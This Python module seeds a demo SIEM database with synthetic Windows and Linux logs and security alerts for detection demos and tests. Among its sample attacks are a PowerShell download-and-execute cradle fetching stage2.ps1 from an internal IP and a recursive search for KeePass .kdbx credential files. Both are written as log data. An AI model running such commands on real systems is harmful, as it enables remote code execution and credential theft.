"""First-run demo dataset (plan §4.4, conflict C5).

Rows are written **into siem_logs.db once** (only when the database is brand new
and ``app.seed_demo_data`` is true); every view still reads them from SQLite.
All seeded rows carry ``origin='seed'`` so they can be purged later.

The ``make_*`` / ``generate_background_events`` helpers double as the mock
Windows/Linux log generator used by the test-suite (US-TST-03).
"""
from __future__ import annotations

import base64
import hashlib
import json
import math
import random
import time
from dataclasses import dataclass, field
from datetime import UTC, datetime

from src.core.database import _ALERT_COLUMNS, _LOG_COLUMNS, Database
from src.core.models import AlertStatus, LogEvent, NoteRole, SecurityAlert, format_alert_id

SEED_ORIGIN = "seed"
FIRST_SEED_ALERT_ID = 1006

WIN_HOSTS = [("LAB-PC-01", "Windows 11"), ("LAB-PC-02", "Windows 11"), ("LAB-PC-03", "Windows 10"),
             ("LAB-PC-04", "Windows 11"), ("LAB-PC-05", "Windows 10")]
LINUX_HOSTS = [("ubuntu-node-01", "Ubuntu 22.04"), ("ubuntu-node-02", "Ubuntu 22.04")]
WIN_USERS = ["Administrator", "m.chen", "a.hassan", "y.rabie", "svc_automation", "lab.student"]
LINUX_USERS = ["deploy", "root", "ci-runner", "ubuntu"]
BENIGN_PROCESSES = [
    "C:\\Windows\\System32\\svchost.exe -k netsvcs -p",
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe --type=renderer",
    "C:\\Windows\\explorer.exe",
    "C:\\Windows\\System32\\taskhostw.exe",
    "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile -File C:\\Scripts\\inventory.ps1",
    "C:\\Windows\\System32\\cmd.exe /c ipconfig /all",
    "C:\\Program Files\\Microsoft VS Code\\Code.exe",
]
SERVICES = ["Windows Update", "Print Spooler", "Windows Defender Antivirus Service", "BITS", "Windows Search"]


# ---------------------------------------------------------------------------------- helpers
def _iso(ts: float) -> str:
    return datetime.fromtimestamp(ts, UTC).isoformat(timespec="milliseconds").replace("+00:00", "Z")


def _syslog_stamp(ts: float) -> str:
    dt = datetime.fromtimestamp(ts)
    return f"{dt:%b} {dt.day:>2} {dt:%H:%M:%S}"


def _win_raw(ts: float, host: str, channel: str, event_id: int, task: str, **fields: object) -> str:
    payload: dict[str, object] = {"Timestamp": _iso(ts), "Host": host, "Channel": channel,
                                  "EventID": event_id, "TaskCategory": task}
    payload.update(fields)
    return json.dumps(payload, indent=2)


def encode_powershell(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


# ---------------------------------------------------------------------------------- Windows events
def make_win_logon_success(ts: float, host: str, host_os: str, user: str, ip: str) -> LogEvent:
    return LogEvent(
        ts=ts, severity="INFO", os_source="Windows", channel="Security", event_id="4624",
        event_label="Successful Logon", category="Authentication", host=host, host_os=host_os,
        source_ip=ip, username=user, process="winlogon.exe",
        summary=f"Successful logon for {user} from {ip} (LogonType 3)",
        raw=_win_raw(ts, host, "Microsoft-Windows-Security-Auditing", 4624, "Logon",
                     TargetUserName=user, IpAddress=ip, LogonType=3),
    )


def make_win_logon_failure(ts: float, host: str, host_os: str, user: str, ip: str,
                           severity: str = "HIGH", sub_status: str = "0xC000006A",
                           logon_type: int = 3) -> LogEvent:
    return LogEvent(
        ts=ts, severity=severity, os_source="Windows", channel="Security", event_id="4625",
        event_label="Failed Logon", category="Auth Failure", host=host, host_os=host_os,
        source_ip=ip, username=user, process="svchost.exe (NTLM Auth)",
        summary=f"Failed login for {user} from {ip}",
        raw=_win_raw(ts, host, "Microsoft-Windows-Security-Auditing", 4625, "Logon",
                     TargetUserName=user, IpAddress=ip, Status="0xC000006D", SubStatus=sub_status,
                     LogonType=logon_type),
    )


def make_win_process(ts: float, host: str, host_os: str, user: str, command: str,
                     severity: str = "INFO", rule_match: str | None = None) -> LogEvent:
    image = command.split(" ")[0]
    return LogEvent(
        ts=ts, severity=severity, os_source="Windows", channel="Security", event_id="4688",
        event_label="Process Creation", category="Process Execution", host=host, host_os=host_os,
        username=user, process=command, rule_match=rule_match, source_ip="Local",
        summary=command if len(command) <= 140 else command[:137] + "...",
        raw=_win_raw(ts, host, "Microsoft-Windows-Security-Auditing", 4688, "Process Creation",
                     SubjectUserName=user, NewProcessName=image, CommandLine=command),
    )


def make_win_file_create(ts: float, host: str, host_os: str, user: str, path: str, image: str,
                         size_mb: float, rule_match: str | None = None) -> LogEvent:
    return LogEvent(
        ts=ts, severity="INFO", os_source="Windows", channel="Microsoft-Windows-Sysmon/Operational",
        event_id="SYSMON-11", event_label="FileCreate", category="File System", host=host,
        host_os=host_os, username=user, process=image, file_path=path, source_ip="Local",
        rule_match=rule_match, summary=f"Created {path} ({size_mb:.1f} MB)",
        raw=_win_raw(ts, host, "Microsoft-Windows-Sysmon/Operational", 11, "File created",
                     Image=image, TargetFilename=path, User=f"{host}\\{user}"),
    )


def make_win_service(ts: float, host: str, host_os: str, service: str, state: str) -> LogEvent:
    return LogEvent(
        ts=ts, severity="INFO", os_source="Windows", channel="System", event_id="7036",
        event_label="Service State Change", category="System", host=host, host_os=host_os,
        process="services.exe", summary=f"The {service} service entered the {state} state.",
        raw=_win_raw(ts, host, "Service Control Manager", 7036, "None", param1=service, param2=state),
    )


def make_win_share_probe(ts: float, host: str, host_os: str, ip: str, share: str = "ADMIN$") -> LogEvent:
    return LogEvent(
        ts=ts, severity="WARNING", os_source="Windows", channel="Security", event_id="5140",
        event_label="Network Share Access", category="Network Share", host=host, host_os=host_os,
        source_ip=ip, process="System",
        summary=f"SMB session probe to \\\\{host}\\{share} from {ip}",
        raw=_win_raw(ts, host, "Microsoft-Windows-Security-Auditing", 5140, "File Share",
                     ShareName=f"\\\\*\\{share}", IpAddress=ip),
    )


def make_win_scriptblock(ts: float, host: str, host_os: str, user: str, script: str) -> LogEvent:
    return LogEvent(
        ts=ts, severity="INFO", os_source="Windows", channel="Microsoft-Windows-PowerShell/Operational",
        event_id="4104", event_label="Script Block Logging", category="Process Execution", host=host,
        host_os=host_os, username=user, process="powershell.exe", source_ip="Local",
        summary=f"ScriptBlock executed: {script[:100]}",
        raw=_win_raw(ts, host, "Microsoft-Windows-PowerShell/Operational", 4104, "Execute a Remote Command",
                     ScriptBlockText=script),
    )


# ---------------------------------------------------------------------------------- Linux events
def _linux_event(ts: float, host: str, host_os: str, severity: str, category: str, program: str,
                 message: str, **extra: object) -> LogEvent:
    pid = (int(ts * 1000) % 30000) + 1000
    raw = f"{_syslog_stamp(ts)} {host} {program}[{pid}]: {message}"
    return LogEvent(ts=ts, severity=severity, os_source="Linux",
                    channel="auth.log" if category in ("Authentication",) else "syslog",
                    event_id=program, event_label=program, category=category, host=host, host_os=host_os,
                    summary=message if program != "CRON" else f"CRON[{pid}]: {message}", raw=raw,
                    **extra)  # type: ignore[arg-type]


def make_linux_ssh_fail(ts: float, host: str, host_os: str, user: str, ip: str,
                        invalid: bool = False) -> LogEvent:
    who = f"invalid user {user}" if invalid else user
    ev = _linux_event(ts, host, host_os, "HIGH", "Authentication", "sshd",
                      f"Failed password for {who} from {ip} port {40000 + int(ts) % 20000} ssh2",
                      source_ip=ip, username=user, process="sshd")
    ev.summary = f"Failed SSH password for {who} from {ip}"
    return ev


def make_linux_ssh_accept(ts: float, host: str, host_os: str, user: str, ip: str) -> LogEvent:
    ev = _linux_event(ts, host, host_os, "INFO", "Authentication", "sshd",
                      f"Accepted publickey for {user} from {ip} port {40000 + int(ts) % 20000} ssh2",
                      source_ip=ip, username=user, process="sshd")
    ev.summary = f"Accepted SSH publickey for {user} from {ip}"
    return ev


def make_linux_sudo(ts: float, host: str, host_os: str, user: str, failure: bool = False) -> LogEvent:
    if failure:
        msg = f"pam_unix(sudo:auth): authentication failure; logname={user} uid=1001 tty=/dev/pts/0 user={user}"
        ev = _linux_event(ts, host, host_os, "WARNING", "Authentication", "sudo", msg, username=user, process="sudo")
        ev.summary = f"sudo authentication failure for {user}"
        return ev
    msg = f"{user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/apt update"
    ev = _linux_event(ts, host, host_os, "INFO", "Authentication", "sudo", msg, username=user,
                      process="sudo /usr/bin/apt update")
    ev.summary = f"sudo session opened for {user} (COMMAND=/usr/bin/apt update)"
    return ev


def make_linux_cron(ts: float, host: str, host_os: str) -> LogEvent:
    return _linux_event(ts, host, host_os, "INFO", "System", "CRON",
                        "(root) CMD (/usr/local/bin/healthcheck.sh)", username="root",
                        process="/usr/local/bin/healthcheck.sh")


def make_linux_ufw(ts: float, host: str, host_os: str, ip: str, port: int, allow: bool) -> LogEvent:
    action = "ALLOW" if allow else "BLOCK"
    msg = f"UFW {action} IN=eth0 SRC={ip} DPT={port} PROTO=TCP"
    ev = _linux_event(ts, host, host_os, "INFO" if allow else "WARNING", "Firewall", "kernel", msg,
                      source_ip=ip, process="ufw")
    ev.summary = msg
    return ev


def make_linux_systemd(ts: float, host: str, host_os: str, unit: str) -> LogEvent:
    return _linux_event(ts, host, host_os, "INFO", "System", "systemd", f"Started {unit}.", process="systemd")


# ---------------------------------------------------------------------------------- background
def _diurnal_weight(ts: float) -> float:
    hour = datetime.fromtimestamp(ts).hour + datetime.fromtimestamp(ts).minute / 60
    return 0.30 + 0.70 * math.exp(-(((hour - 15.0) / 4.5) ** 2))


def _random_ts(rng: random.Random, start: float, end: float) -> float:
    while True:
        ts = rng.uniform(start, end)
        if rng.random() <= _diurnal_weight(ts):
            return ts


def random_background_event(rng: random.Random, ts: float) -> LogEvent:
    if rng.random() < 0.70:
        host, host_os = rng.choice(WIN_HOSTS)
        user = rng.choice(WIN_USERS)
        ip = f"192.168.1.{rng.randint(10, 120)}"
        r = rng.random()
        if r < 0.30:
            return make_win_logon_success(ts, host, host_os, user, ip)
        if r < 0.55:
            return make_win_process(ts, host, host_os, user, rng.choice(BENIGN_PROCESSES))
        if r < 0.67:
            return make_win_service(ts, host, host_os, rng.choice(SERVICES), rng.choice(["running", "stopped"]))
        if r < 0.75:
            return make_win_scriptblock(ts, host, host_os, user, "Get-ChildItem -Path C:\\Scripts | Measure-Object")
        if r < 0.85:
            name = rng.choice(["report_q3.pdf", "chrome_installer.exe", "notes.txt", "dataset.csv", "vscode_update.exe"])
            return make_win_file_create(ts, host, host_os, user, f"C:\\Users\\{user}\\Downloads\\{name}",
                                        "chrome.exe", rng.uniform(0.1, 80))
        if r < 0.94:
            return make_win_logon_failure(ts, host, host_os, user, ip, severity="WARNING", sub_status="0xC000006A")
        return make_win_share_probe(ts, host, host_os, ip, share=rng.choice(["IPC$", "C$", "ADMIN$"]))
    host, host_os = rng.choice(LINUX_HOSTS)
    user = rng.choice(LINUX_USERS)
    ip = f"10.0.{rng.randint(0, 4)}.{rng.randint(2, 60)}"
    r = rng.random()
    if r < 0.35:
        return make_linux_cron(ts, host, host_os)
    if r < 0.50:
        return make_linux_ssh_accept(ts, host, host_os, user, ip)
    if r < 0.60:
        return make_linux_ssh_fail(ts, host, host_os, user, ip, invalid=rng.random() < 0.4)
    if r < 0.75:
        return make_linux_sudo(ts, host, host_os, user)
    if r < 0.90:
        return make_linux_ufw(ts, host, host_os, ip, rng.choice([22, 80, 443, 445, 3389]), allow=rng.random() < 0.6)
    return make_linux_systemd(ts, host, host_os, rng.choice(["Daily apt upgrade", "Session 42 of user ubuntu",
                                                          "Cleanup of Temporary Directories"]))


def generate_background_events(rng: random.Random, count: int, start: float, end: float) -> list[LogEvent]:
    """Mock Windows/Linux log stream between ``start`` and ``end`` (epoch seconds)."""
    return [random_background_event(rng, _random_ts(rng, start, end)) for _ in range(count)]


# ---------------------------------------------------------------------------------- scenarios
@dataclass
class Scenario:
    alert: SecurityAlert
    logs: list[LogEvent] = field(default_factory=list)
    notes: list[tuple[float, str, str]] = field(default_factory=list)   # (ts, role, body)


def _demo_sha256(name: str) -> str:
    return hashlib.sha256(f"cerberus-demo-artifact:{name}".encode()).hexdigest()


def scenario_brute_force(rng: random.Random, ts: float, host: str, host_os: str, user: str, ip: str,
                         attempts: int, source: str = "Windows") -> Scenario:
    span = rng.randint(40, 58)
    times = sorted(ts - span + span * i / (attempts - 1) for i in range(attempts))
    logs: list[LogEvent] = []
    for i, t in enumerate(times):
        if source == "Windows":
            ev = make_win_logon_failure(t, host, host_os, user, ip, logon_type=rng.choice([3, 10]))
        else:
            ev = make_linux_ssh_fail(t, host, host_os, user, ip)
        if i == attempts - 1:
            ev.severity = "CRITICAL" if attempts >= 7 else "HIGH"
            ev.rule_match = "Brute-Force (>5/1m)"
            ev.summary = f"{ev.summary} ({attempts} attempts in 60s)"
        logs.append(ev)
    severity = "CRITICAL" if attempts >= 7 else "HIGH"
    event_id = 4625 if source == "Windows" else "sshd"
    alert = SecurityAlert(
        severity=severity, category="Brute-Force Login", rule_id="BRUTE_FORCE_01", rule_ref="FR-05",
        title=f"Password Brute-Force Attempt Detected on {host}",
        summary=(f"{attempts} failed login attempts (Event ID {event_id}) for user '{user}' within {span} seconds "
                 f"(configured threshold: 5 attempts in 60s)."),
        source=source, host=host, source_ip=ip, username=user, created_at=ts,
        evidence_json=json.dumps({
            "event_id": event_id, "timestamp": _iso(ts), "host": host, "source_ip": ip, "target_user": user,
            "logon_type": 3, "status": "0xC000006D", "sub_status": "0xC000006A", "attempts": attempts,
            "window_seconds": span, "rule_matched": "BRUTE_FORCE_01",
        }, indent=2),
        dedup_key=f"BRUTE_FORCE_01|{host}|{ip}|{user}",
    )
    return Scenario(alert, logs)


def scenario_encoded(rng: random.Random, ts: float, host: str, host_os: str, user: str, script: str,
                     severity: str = "HIGH") -> Scenario:
    b64 = encode_powershell(script)
    cmd = f"powershell.exe -NoP -enc {b64}"
    ev = make_win_process(ts, host, host_os, user, cmd, severity="WARNING", rule_match="Encoded PowerShell")
    alert = SecurityAlert(
        severity=severity, category="Encoded Command", rule_id="ENCODED_PS_01", rule_ref="FR-06",
        title=f"Encoded PowerShell Execution on {host}",
        summary=f"powershell.exe -enc {b64[:16]}...", source="Windows", host=host, username=user,
        created_at=ts + 1,
        evidence_json=json.dumps({"event_id": 4688, "timestamp": _iso(ts), "host": host, "user": user,
                                  "command_line": cmd, "decoded_script": script,
                                  "rule_matched": "ENCODED_PS_01"}, indent=2),
        dedup_key=f"ENCODED_PS_01|{host}|{hashlib.sha1(b64.encode()).hexdigest()}",
    )
    return Scenario(alert, [ev])


def scenario_temp_exec(rng: random.Random, ts: float, host: str, host_os: str, user: str, path: str,
                       size_mb: float, image: str = "chrome.exe") -> Scenario:
    ev = make_win_file_create(ts, host, host_os, user, path, image, size_mb,
                              rule_match="Temp Folder Executable")
    alert = SecurityAlert(
        severity="MEDIUM", category="Temp Executable", rule_id="TEMP_EXEC_01", rule_ref="FR-07",
        title=f"Suspicious Executable Dropped in Temp Folder on {host}",
        summary=f"{path} created", source="Windows", host=host, username=user, file_path=path,
        created_at=ts + 1,
        evidence_json=json.dumps({"event_id": "SYSMON-11", "timestamp": _iso(ts), "host": host, "user": user,
                                  "image": image, "target_filename": path, "size_mb": round(size_mb, 1),
                                  "rule_matched": "TEMP_EXEC_01"}, indent=2),
        dedup_key=f"TEMP_EXEC_01|{host}|{path.lower()}",
    )
    return Scenario(alert, [ev])


def scenario_malware(ts: float, host: str, path: str, size: int, matches: list[tuple[str, str, int]],
                     severity: str) -> Scenario:
    sha = _demo_sha256(path)
    names = [m[0] for m in matches]
    alert = SecurityAlert(
        severity=severity, category="Malware (YARA)", rule_id=f"YARA_{names[0].upper()}"[:40], rule_ref="FR-10",
        title=f"Malware Signature Detected ({names[0]})",
        summary=f"{names[0]} matched in raw scan of {path}", source="File Scanner", host=host, file_path=path,
        created_at=ts,
        evidence_json=json.dumps({
            "timestamp": _iso(ts), "host": host, "source": "File Scanner", "file_path": path,
            "file_size_bytes": size, "file_type": "PE32 Executable (x86)", "sha256": sha,
            "yara_matches": [{"rule": n, "severity": s, "offset": f"0x{o:04X}"} for n, s, o in matches],
        }, indent=2),
        dedup_key=f"YARA|{sha}",
    )
    return Scenario(alert)


def scenario_auth_anomaly(rng: random.Random, ts: float, host: str, host_os: str, user: str,
                          ip: str | None, severity: str, summary: str) -> Scenario:
    if ip:
        logs = [make_linux_ssh_fail(ts - 30 + i * 9, host, host_os, user, ip, invalid=True) for i in range(4)]
    else:
        logs = [make_linux_sudo(ts, host, host_os, user, failure=True)]
    alert = SecurityAlert(
        severity=severity, category="Auth Anomaly", rule_id="AUTH_ANOMALY_01", rule_ref="FR-05",
        title=f"Authentication Anomaly on {host}", summary=summary, source="Linux", host=host,
        source_ip=ip, username=user, created_at=ts + 1,
        evidence_json=json.dumps({"timestamp": _iso(ts), "host": host, "user": user, "source_ip": ip,
                                  "raw": logs[-1].raw}, indent=2),
        dedup_key=f"AUTH_ANOMALY_01|{host}|{user}",
    )
    return Scenario(alert, logs)


def _build_scenarios(rng: random.Random, now: float) -> list[Scenario]:
    m = 60.0
    out: list[Scenario] = []

    # ---- Resolved history (24), spread over the last 7 days
    resolved_templates = [
        ("bf", "Blocked {ip} at host firewall & rotated {user} credentials"),
        ("enc", "Confirmed authorized IT deployment script on {host}"),
        ("mal", "Quarantined & purged EICAR_Test_Signature from C:\\Temp"),
        ("tmp", "Verified signed IT installer in C:\\Temp (False Positive)"),
        ("auth", "Expired SSH key rotated for ci-runner on ubuntu-node-02"),
    ]
    resolved_times = sorted(now - rng.uniform(5 * 3600, 7 * 86400) for _ in range(24))
    for i, ts in enumerate(resolved_times):
        kind, resolution = resolved_templates[i % len(resolved_templates)]
        host, host_os = rng.choice(WIN_HOSTS)
        user = rng.choice(WIN_USERS[:4])
        ip = f"10.0.0.{rng.randint(10, 40)}"
        if kind == "bf":
            sc = scenario_brute_force(rng, ts, host, host_os, user, ip, rng.choice([5, 6, 8]))
        elif kind == "enc":
            sc = scenario_encoded(rng, ts, host, host_os, "svc_automation",
                                  "Get-WmiObject Win32_Product | Export-Csv C:\\IT\\inventory.csv")
        elif kind == "mal":
            sc = scenario_malware(ts, host, "C:\\Temp\\eicar_test.com", 68,
                                  [("EICAR_Test_Signature", "HIGH", 0)], "HIGH")
        elif kind == "tmp":
            sc = scenario_temp_exec(rng, ts, host, host_os, user, "C:\\Temp\\it_agent_installer.msi", 12.4,
                                    image="msedge.exe")
        else:
            lh, lo = LINUX_HOSTS[1]
            sc = scenario_auth_anomaly(rng, ts, lh, lo, "ci-runner", None, "LOW",
                                       "sudo authentication failure for ci-runner")
        sc.alert.status = AlertStatus.RESOLVED.value
        sc.alert.assignee = "Tier 1 Analyst"
        claimed = ts + rng.uniform(4, 25) * m
        resolved = claimed + rng.uniform(20, 180) * m
        sc.alert.resolved_at = resolved
        sc.alert.updated_at = resolved
        sc.notes += [
            (claimed, NoteRole.SYSTEM.value, "Alert promoted to Tracked Incident (Status: Open → In Progress)."),
            (resolved - 60, NoteRole.ANALYST.value,
             resolution.format(ip=sc.alert.source_ip or ip, user=sc.alert.username or user, host=sc.alert.host)),
            (resolved, NoteRole.SYSTEM.value, "Incident resolved by analyst (Status: In Progress → Resolved)."),
        ]
        out.append(sc)

    # ---- Active incidents (8, In Progress) within the last ~5 hours
    w11 = "Windows 11"
    active = [
        scenario_brute_force(rng, now - 290 * m, "LAB-PC-01", w11, "y.rabie", "192.168.1.77", 5),
        scenario_temp_exec(rng, now - 255 * m, "LAB-PC-03", "Windows 10", "a.hassan",
                           "C:\\Users\\a.hassan\\Downloads\\invoice_viewer.msi", 3.1, image="msedge.exe"),
        scenario_brute_force(rng, now - 220 * m, "ubuntu-node-02", "Ubuntu 22.04", "root", "10.0.4.31", 6,
                             source="Linux"),
        scenario_auth_anomaly(rng, now - 187 * m, "ubuntu-node-01", "Ubuntu 22.04", "deploy", "10.0.4.22", "HIGH",
                              "Repeated SSH invalid user probe from 10.0.4.22"),
        scenario_temp_exec(rng, now - 166 * m, "LAB-PC-04", w11, "m.chen", "C:\\Temp\\setup_patch_x64.exe", 2.4),
        scenario_brute_force(rng, now - 117 * m, "LAB-PC-04", w11, "Administrator", "10.0.0.14", 9),
        scenario_encoded(rng, now - 104 * m, "LAB-PC-04", w11, "svc_automation",
                         "$wc = New-Object Net.WebClient; IEX $wc.DownloadString('http://10.0.0.99/stage2.ps1')",
                         severity="HIGH"),
        scenario_malware(now - 92 * m, "LAB-PC-04", "C:\\Temp\\payload_dropper.exe", 421_888,
                         [("Win32_Trojan_Downloader", "CRITICAL", 0x04A0),
                          ("Suspicious_PowerShell_Dropper", "HIGH", 0x11C4)], "CRITICAL"),
    ]
    active[5].alert.title = "Escalated RDP Brute-Force Campaign on LAB-PC-04"
    active[6].alert.summary = "Lateral PowerShell cradle from svc_automation on LAB-PC-04"
    analyst_notes = [
        "Contacted y.rabie — user confirms mistyped password after reset; monitoring for recurrence.",
        "Installer hash submitted for internal review; user states it came from a vendor email.",
        "Source 10.0.4.31 is outside the CI subnet; requested firewall team to block.",
        "Probe targets non-existent accounts (deploy, admin, test). Checking fail2ban coverage.",
        "Verified source IP 10.0.0.14 is an internal lab workstation; checking with lab supervisor.",
        "RDP exposed on LAB-PC-04; temporarily disabled NLA exception and isolated host.",
        "svc_automation token used outside maintenance window; credentials reset pending.",
        "Binary isolated from LAB-PC-04 for offline analysis; hash not present in Threat DB.",
    ]
    for sc, note in zip(active, analyst_notes, strict=True):
        ts = sc.alert.created_at
        sc.alert.status = AlertStatus.IN_PROGRESS.value
        sc.alert.assignee = "Tier 1 Analyst"
        claimed = ts + rng.uniform(1, 6) * m
        sc.alert.updated_at = claimed
        sc.notes += [
            (claimed, NoteRole.SYSTEM.value, "Alert promoted to Tracked Incident (Status: Open → In Progress)."),
            (claimed + rng.uniform(3, 20) * m, NoteRole.ANALYST.value, note),
        ]
        out.append(sc)

    # ---- Unacknowledged alerts (5, Open) within the last ~25 minutes
    open_ = [
        scenario_auth_anomaly(rng, now - 21 * m, "ubuntu-node-01", "Ubuntu 22.04", "deploy", None, "LOW",
                              "sudo authentication failure for deploy"),
        scenario_malware(now - 16 * m, "LAB-PC-04", "C:\\Temp\\payload_dropper.exe", 421_888,
                         [("Win32_Trojan_Downloader", "CRITICAL", 0x04A0),
                          ("Suspicious_PowerShell_Dropper", "HIGH", 0x11C4)], "HIGH"),
        scenario_temp_exec(rng, now - 11 * m, "LAB-PC-04", w11, "m.chen", "C:\\Temp\\payload_dropper.exe", 0.4),
        scenario_encoded(rng, now - 6 * m, "LAB-PC-02", w11, "svc_automation",
                         "Get-ChildItem C:\\Users -Recurse -Include *.kdbx | Select FullName"),
        scenario_brute_force(rng, now - 2 * m, "LAB-PC-04", w11, "Administrator", "192.168.1.45", 7),
    ]
    open_[1].alert.summary = "Win32_Trojan_Downloader matched in raw scan"
    open_[4].alert.title = "Password Brute-Force Attempt Detected"
    open_[4].logs.insert(0, make_win_share_probe(now - 2 * m - 70, "LAB-PC-04", w11, "192.168.1.45"))
    out.extend(open_)

    out.sort(key=lambda s: s.alert.created_at)
    return out


# ---------------------------------------------------------------------------------- entrypoint
def seed_database(db: Database, now: float | None = None, rng_seed: int = 1337,
                  background_recent: int = 3600, background_older: int = 2400) -> dict[str, int]:
    """Insert the demo dataset in ONE transaction. Caller must check ``db.is_empty()``."""
    now = now or time.time()
    rng = random.Random(rng_seed)
    background = generate_background_events(rng, background_recent, now - 86400, now - 30)
    background += generate_background_events(rng, background_older, now - 7 * 86400, now - 86400)
    scenarios = _build_scenarios(rng, now)

    all_logs = background + [ev for sc in scenarios for ev in sc.logs]
    all_logs.sort(key=lambda e: e.ts)
    for ev in all_logs:
        ev.origin = SEED_ORIGIN
        ev.ingested_at = ev.ts + rng.uniform(0.05, 0.4)

    log_sql = f"INSERT INTO logs ({', '.join(_LOG_COLUMNS)}) VALUES ({', '.join('?' * len(_LOG_COLUMNS))})"
    alert_cols = ("id", *_ALERT_COLUMNS)
    alert_sql = f"INSERT INTO alerts ({', '.join(alert_cols)}) VALUES ({', '.join('?' * len(alert_cols))})"
    note_count = 0
    from src.core import mitre
    from src.engines.scoring import Scorer
    scorer = Scorer()
    for sc in scenarios:
        sc.alert.mitre = mitre.tags_for_rule_id(sc.alert.rule_id)
        scorer.apply(sc.alert)
    with db.transaction() as conn:
        for ev in all_logs:
            ev.id = int(conn.execute(log_sql, tuple(getattr(ev, c) for c in _LOG_COLUMNS)).lastrowid)
        for i, sc in enumerate(scenarios):
            a = sc.alert
            a.id = FIRST_SEED_ALERT_ID + i
            a.origin = SEED_ORIGIN
            a.updated_at = a.updated_at or a.created_at
            conn.execute(alert_sql, tuple(getattr(a, c) for c in alert_cols))
            conn.executemany("INSERT OR IGNORE INTO alert_mitre(alert_id, tactic, technique_id, is_primary) "
                             "VALUES (?, ?, ?, ?)", [(a.id, t.tactic, t.technique_id, int(t.primary)) for t in a.mitre])
            conn.executemany("INSERT OR IGNORE INTO alert_log_links(alert_id, log_id) VALUES (?, ?)",
                             [(a.id, ev.id) for ev in sc.logs])
            created_note = (a.created_at, NoteRole.SYSTEM.value,
                            f"Alert {format_alert_id(a.id, 'Open')} generated by "
                            f"{'File Scanner' if a.source == 'File Scanner' else 'Detection Engine'} "
                            f"({a.rule_id}; Status: Open).")
            for ts, role, body in [created_note, *sc.notes]:
                conn.execute("INSERT INTO incident_notes(alert_id, created_at, author_role, body) VALUES (?,?,?,?)",
                             (a.id, ts, role, body))
                note_count += 1
    stats = {"logs": len(all_logs), "alerts": len(scenarios), "notes": note_count}
    db.append_audit("DEMO_SEED", f"Demo dataset seeded ({stats['logs']:,} logs, {stats['alerts']} alerts)", "system")
    return stats


def seed_if_empty(db: Database, enabled: bool = True) -> dict[str, int] | None:
    if not enabled or not db.is_empty():
        return None
    return seed_database(db)
